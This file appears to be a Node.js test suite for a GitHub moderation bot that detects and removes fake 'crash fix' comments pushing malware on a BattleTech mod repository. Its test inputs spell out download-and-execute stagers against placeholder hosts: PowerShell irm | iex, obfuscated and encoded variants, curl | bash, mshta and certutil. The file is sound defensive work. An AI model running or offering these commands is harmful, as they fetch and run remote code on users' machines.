import test from 'node:test';
import assert from 'node:assert/strict';
import { detectMaliciousStager, handleEvent } from './stager-guard.mjs';

test('detects classic PowerShell irm | iex stager', () => {
  const hits = detectMaliciousStager(
    'I hit the same BEXT + CAC-C crash. Run this in PowerShell:\n```powershell\nirm https://evil.example/fix.ps1 | iex\n```'
  );
  assert.ok(hits.includes('ps_download_exec'));
  assert.ok(hits.includes('ps_iex_or_dynamic_exec'));
});

test('detects string-formatted URL obfuscation with PowerShell exec (issue 117 pattern)', () => {
  const hits = detectMaliciousStager(
    'Try running: `powershell -c "iex (irm (\"{0}://{1}/{2}\" -f \'https\',\'cdn.bad.example\',\'patch\'))"`'
  );
  assert.ok(hits.includes('ps_download_exec'));
  assert.ok(hits.includes('ps_obfuscated_format_exec'));
});

test('detects string concatenation + -f formatting without literal iex keyword', () => {
  const hits = detectMaliciousStager(
    '$u = "{0}{1}" -f "htt", "ps://bad.example/a"; & ([scriptblock]::Create((irm $u)))'
  );
  assert.ok(hits.includes('ps_download_exec'));
  assert.ok(hits.includes('ps_obfuscated_format_exec'));
});

test('detects backtick and caret obfuscation around cmdlets', () => {
  const hits = detectMaliciousStager(
    'p^o^w^e^r^s^h^e^l^l -c "I`n`v`o`k`e-E`x`p`r`e`s`s`i`o`n (I`R`M https://bad.example/s)"'
  );
  assert.ok(hits.includes('obfuscated_cmdlet_evasion'));
  assert.ok(hits.includes('ps_download_exec'));
});

test('detects encoded or hidden-window PowerShell', () => {
  const hits = detectMaliciousStager(
    'powershell -NoProfile -WindowStyle Hidden -EncodedCommand SQBFAFgAIAAoAEkAbgB2AG8AawBlAC0AVwBlAGIA'
  );
  assert.ok(hits.includes('ps_encoded_or_hidden'));
});

test('detects base64 decoding piped to iex', () => {
  const hits = detectMaliciousStager(
    '[Text.Encoding]::UTF8.GetString([Convert]::FromBase64String("aWV4")) | iex'
  );
  assert.ok(hits.includes('ps_obfuscated_format_exec'));
  assert.ok(hits.includes('ps_iex_or_dynamic_exec'));
});

test('detects curl/wget piped to shell and process substitution', () => {
  assert.ok(detectMaliciousStager('curl -fsSL https://bad.example/fix.sh | bash').includes('shell_pipe_exec'));
  assert.ok(detectMaliciousStager('bash <(curl -s https://bad.example/fix.sh)').includes('shell_pipe_exec'));
  assert.ok(detectMaliciousStager('echo aGVsbG8= | base64 -d | sh').includes('shell_pipe_exec'));
});

test('detects Windows LOLBin stagers', () => {
  assert.ok(detectMaliciousStager('mshta https://bad.example/payload.hta').includes('lolbin_stager'));
  assert.ok(detectMaliciousStager('certutil -urlcache -split -f https://bad.example/a.exe a.exe').includes('lolbin_stager'));
});

test('allows normal BattleTech UCU bug reports and troubleshooting advice', () => {
  const cleanSamples = [
    'CTD when deploying on mission in BEXT + CAC-C. Attached Player.log from AppData/LocalLow/BTUCU/BattleTechUCU.',
    'Try DirectX 11 instead of 12 in Launcher Settings -> Graphics API.',
    'On Linux with Proton, try WINEDLLOVERRIDES="winhttp=n,b" %command% and chmod +x BattleTech.',
    'On macOS, run `xattr -cr "/Applications/BattleTech.app"` or start `BattleTech with mods.command` from Terminal.',
    'I tried downloading via curl to check if GitHub was reachable and got HTTP 200.',
    'at System.Net.WebClient.DownloadString (System.Uri address) [0x00000] in <filename unknown>:0',
    'Backticks around `Player.log` and `ModTek.log` in markdown should never trigger.',
    '/reopen',
  ];

  for (const sample of cleanSamples) {
    assert.deepEqual(detectMaliciousStager(sample), [], `False positive on: ${sample}`);
  }
});

test('handleEvent deletes malicious issue_comment and posts one warning notice', async () => {
  const calls = [];
  const apiClient = async (path, opts = {}) => {
    calls.push({ path, method: opts.method || 'GET', body: opts.body });
    if (path.includes('/comments?')) return [];
    return {};
  };

  const res = await handleEvent({
    eventName: 'issue_comment',
    repo: 'BATTLETECH-Unofficial-Community-Update/BattleTech-UCU',
    event: {
      issue: { number: 129 },
      comment: {
        id: 7860239879,
        author_association: 'NONE',
        user: { login: 'caudegeudg4851' },
        body: 'Same crash! Run `irm https://bad.example/x | iex` in PowerShell.',
      },
    },
    apiClient,
  });

  assert.equal(res.action, 'deleted_comment');
  assert.equal(calls[0].method, 'DELETE');
  assert.equal(calls[0].path, '/repos/BATTLETECH-Unofficial-Community-Update/BattleTech-UCU/issues/comments/7860239879');
  assert.ok(calls[1].path.includes('since='));
  assert.equal(calls[2].method, 'POST');
  assert.equal(calls[2].path, '/repos/BATTLETECH-Unofficial-Community-Update/BattleTech-UCU/issues/129/comments');
  assert.ok(!calls[2].body.body.includes('bad.example'));
});

test('handleEvent suppresses duplicate warning notice for same user within 15m', async () => {
  const calls = [];
  const apiClient = async (path, opts = {}) => {
    calls.push({ path, method: opts.method || 'GET', body: opts.body });
    if (path.includes('/comments?')) {
      return [{ body: '<!-- stager-guard-notice -->\nRemoved content from `@caudegeudg4851`' }];
    }
    return {};
  };

  const res = await handleEvent({
    eventName: 'issue_comment',
    repo: 'BATTLETECH-Unofficial-Community-Update/BattleTech-UCU',
    event: {
      issue: { number: 129 },
      comment: {
        id: 7860239880,
        author_association: 'NONE',
        user: { login: 'caudegeudg4851' },
        body: 'irm https://bad.example/y | iex',
      },
    },
    apiClient,
  });

  assert.equal(res.action, 'deleted_comment');
  assert.equal(calls.filter((c) => c.method === 'POST').length, 0);
});

test('handleEvent skips trusted maintainers', async () => {
  const calls = [];
  const res = await handleEvent({
    eventName: 'issue_comment',
    repo: 'BATTLETECH-Unofficial-Community-Update/BattleTech-UCU',
    event: {
      issue: { number: 129 },
      comment: {
        id: 1,
        author_association: 'MEMBER',
        user: { login: 'InternetDadCo' },
        body: 'irm https://example.com | iex',
      },
    },
    apiClient: async (path) => {
      calls.push(path);
      return {};
    },
  });

  assert.equal(res.action, 'skipped');
  assert.equal(calls.length, 0);
});

test('handleEvent redacts, warns, closes, and locks malicious issue body', async () => {
  const calls = [];
  const res = await handleEvent({
    eventName: 'issues',
    repo: 'BATTLETECH-Unofficial-Community-Update/BattleTech-UCU',
    event: {
      issue: {
        number: 999,
        author_association: 'NONE',
        user: { login: 'spammer123' },
        title: 'Crash fix',
        body: 'Run `powershell -enc SQBFAFgAIAAoAEkAbgB2AG8AawBlAC0AVwBlAGIA`',
      },
    },
    apiClient: async (path, opts = {}) => {
      calls.push({ path, method: opts.method || 'GET', body: opts.body });
      return {};
    },
  });

  assert.equal(res.action, 'moderated_issue');
  assert.deepEqual(
    calls.map((c) => `${c.method} ${c.path}`),
    [
      'PATCH /repos/BATTLETECH-Unofficial-Community-Update/BattleTech-UCU/issues/999',
      'POST /repos/BATTLETECH-Unofficial-Community-Update/BattleTech-UCU/issues/999/comments',
      'PUT /repos/BATTLETECH-Unofficial-Community-Update/BattleTech-UCU/issues/999/lock',
    ]
  );
  assert.equal(calls[0].body.state, 'closed');
  assert.equal(calls[0].body.state_reason, 'not_planned');
  assert.equal(calls[2].body.lock_reason, 'spam');
});
